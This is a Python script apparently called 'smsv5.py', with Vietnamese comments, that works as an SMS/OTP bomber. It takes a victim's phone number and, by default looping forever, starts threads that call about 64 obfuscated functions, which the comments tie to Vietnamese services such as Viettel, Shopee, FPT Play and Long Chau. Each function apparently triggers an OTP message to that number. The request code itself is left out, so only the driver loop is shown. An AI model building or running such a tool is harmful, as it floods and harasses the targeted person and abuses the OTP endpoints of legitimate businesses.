import requests
import json
from colorama import Fore, Style
from datetime import datetime, timedelta
from pytz import timezone
import requests
import time
import json
import sys
import random
import string
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import threading
from threading import BoundedSemaphore
import requests
import datetime
import hashlib
import sys
import os

# ... (phần đầu file giữ nguyên) ...

def main():
    # Kiểm tra xem có đủ tham số dòng lệnh không
    if len(sys.argv) < 2:
        print("Cách sử dụng: python smsv5.py <số_điện_thoại> [lượt_lặp]")
        print("Ví dụ: python smsv5.py 0912345678 10")
        return
    
    # Lấy số điện thoại từ tham số dòng lệnh
    sdt = sys.argv[1]
    
    # Lấy số lượt lặp từ tham số dòng lệnh (mặc định là vô hạn nếu không chỉ định)
    try:
        loop_count = int(sys.argv[2]) if len(sys.argv) > 2 else -1  # -1 = vô hạn
    except ValueError:
        print("Số lượt lặp phải là số nguyên!")
        return
    
    print(f"Bắt đầu gửi OTP đến số: {sdt}")
    if loop_count == -1:
        print("Chạy vô hạn lần (nhấn Ctrl+C để dừng)")
    else:
        print(f"Số lượt lặp: {loop_count}")
    
    # Danh sách các hàm gửi OTP
    otp_functions = [
        XWXWWWXWWWXXXXXXWW,  # Sapo
        lIlIlllllllIllIlI,  # Viettel
        S2S22SS22SSSSSSSSS2SS,  # Medicare
        OODOOooDoOOoOoOooDD,  # TV360
        JIILIILJJILJJILJIILLJILI,  # Dienmayxanh
        S222SSSSSS222S2SS2SS22222S,  # Kingfoodmart
        lIIllIlllIIllIIlIllI,  # Mocha Video
        DOOOOoDDDOODDDDoDooO,  # FPT Play
        llIllIIIIlIlIIlIlIlll,  # FPT Play forgot password
        NMMNNNMMNMMMMNNNM,  # Vieon
        XWWWWXWXWXXXXXXWXXW,  # GHN Express
        MNMNNNMNMNMNNNMMNNMN,  # Lotte Mart
        OO00OoO0o0Oo0ooOOo0OOO0o,  # Vay VND
        Oo0oO0ooooo0O000O0ooO,  # Shopee
        LJIJIILJJJLIJLJJILJ,  # Thegioididong
        IlIIIlIlllIlIIlIlIllI,  # FPT Shop
        IlIIlllIIlIIIIlIIllIll,  # WinMart
        ODoOODODDOOOOOODDoDDOO,  # Vietloan
        XXWXWWWXXXXXXWXXXWXXX,  # Lozi
        OOoO0O0OO000Oo00OooO0O0o,  # F88
        xwxwxxxxwwxxwwxwxwxxwxx,  # Spacet
        JLJLLIJJLJLJIIIIJLLLJJJJL,  # Vinpearl
        oOOoDDDDoOoDoOoooO,  # Traveloka
        lIlIIIIIIIIlIlIIlllI,  # Dongplus
        XWWWWXWXXWXXXXXXWXW,  # Nhathuoc Long Chau
        O00oOoOo0O0Oo0OO00OO0,  # Nhathuoc Long Chau 2
        WWWWWWXWXWXWXXWWW,  # Galaxy Play
        xxwxxxxxxxxwwwxwwwxxxxwx,  # Emart Mall
        IllIIlIIIlIIlIIlIlI,  # AhaMove
        xxwwwxwwwwxwxwwxxx,  # Viettel Money
        LJJLIILLLILIJIJLLJL,  # Xanh SM SMS
        WXWWWWXWXWXXWWXWWWXWXXXX,  # Xanh SM Zalo
        DOoODDDDOOoDooOODDODDDO,  # Popeyes
        xwwwwxxxwxwwwxxwxxwxwwx,  # Acheckin
        IIIIIIlIIIlIIIIlIllIIIlII,  # Appota
        lljjjjliiiljijljli,  # Watsons
        liljliiiijijljljl,  # Hoang Phuc
        O0O0OOoOoO0oOoOOOOoo0oOOO0,  # FM.com.vn
        NMNMMMMNMNMNMMNMNN,  # Reebok
        DOooOoOOOODoODoooDO,  # Thefaceshop
        S22SSS2SSSS22222SSS22,  # Beauty Box
        IIIIllllIllIIIIllIIIllI,  # WinMart 2
        mmnmmmnmmmmmmmnmmnnmnnmm,  # Medicare 2
        IIllIllIlllIlllII,  # Futabus
        mmnnmnmnnmmmnnmnmmmmm,  # Viettel Post
        lIIlllIIIllIIIlIIIIIll,  # MyViettel 2
        jijjlljjjijjiiijjiilii,  # Viettel Register
        WWWXXXWWXXXWWWXWWXWXWX,  # Tokyo Life
        XXWWXWWWXXWXWXXXXXW,  # 30Shine
        IJIILJILJLLLJJLLJLJILII,  # Cathay Life
        SS2S22SSSS2S2SS22SSS,  # Dominos
        mmnmnnmnnnmmmnmmmnmnnmm,  # Vinamilk
        MMNNNMMMMMNNNNNNMNNNMMM,  # Batdongsan
        jljijilllljjlijjjll,  # Gumac
        WXXXXWXWWWXWWWXXWXWXXXXXX,  # Mutosi
        MMNMMNMMMNNMNNNMNNN,  # Mutosi 2
        WWXXWWXWWXXWWXWWWWW,  # Vietair
        IILLILJLLLJLIJIJJ,  # Fahasa
        jijiijjijllijijji,  # Shopiness
        WXWWXWXWWWWWXXWWXXWXW,  # Mocha35
        jjljjljjilijijjiljljjiil,  # Bibabo
        OOooDOOoOODOOOoDOoOo,  # Moca
        ljlljjlljiiiljljjlij,  # Pantio
        SS22SSSS22222S2SS2S2S,  # Hàm cuối cùng
    ]
    
    count = 0
    try:
        while loop_count == -1 or count < loop_count:
            count += 1
            if loop_count != -1:
                print(f"\n{'='*50}")
                print(f"Lượt gửi thứ {count}/{loop_count}")
                print(f"{'='*50}")
            else:
                print(f"\n{'='*50}")
                print(f"Lượt gửi thứ {count} (vô hạn)")
                print(f"{'='*50}")
            
            # Tạo thread cho mỗi hàm OTP
            threads = []
            for otp_func in otp_functions:
                thread = threading.Thread(target=otp_func, args=(sdt,))
                threads.append(thread)
                thread.start()
                time.sleep(0.1)  # Tránh gửi quá nhanh
            
            # Chờ tất cả các thread hoàn thành
            for thread in threads:
                thread.join()
            
            print(f"\n✓ Đã hoàn thành lượt gửi {count}")
            if loop_count == -1 or count < loop_count:
                print("⏳ Chờ 5 giây trước khi gửi lượt tiếp theo...")
                time.sleep(5)
    
    except KeyboardInterrupt:
        print("\n\n⚠️ Dừng chương trình theo yêu cầu người dùng")
        print(f"Tổng số lượt đã gửi: {count}")
    
    except Exception as e:
        print(f"\n\n❌ Lỗi xảy ra: {e}")
        print(f"Tổng số lượt đã gửi: {count}")

if __name__ == "__main__":
    main()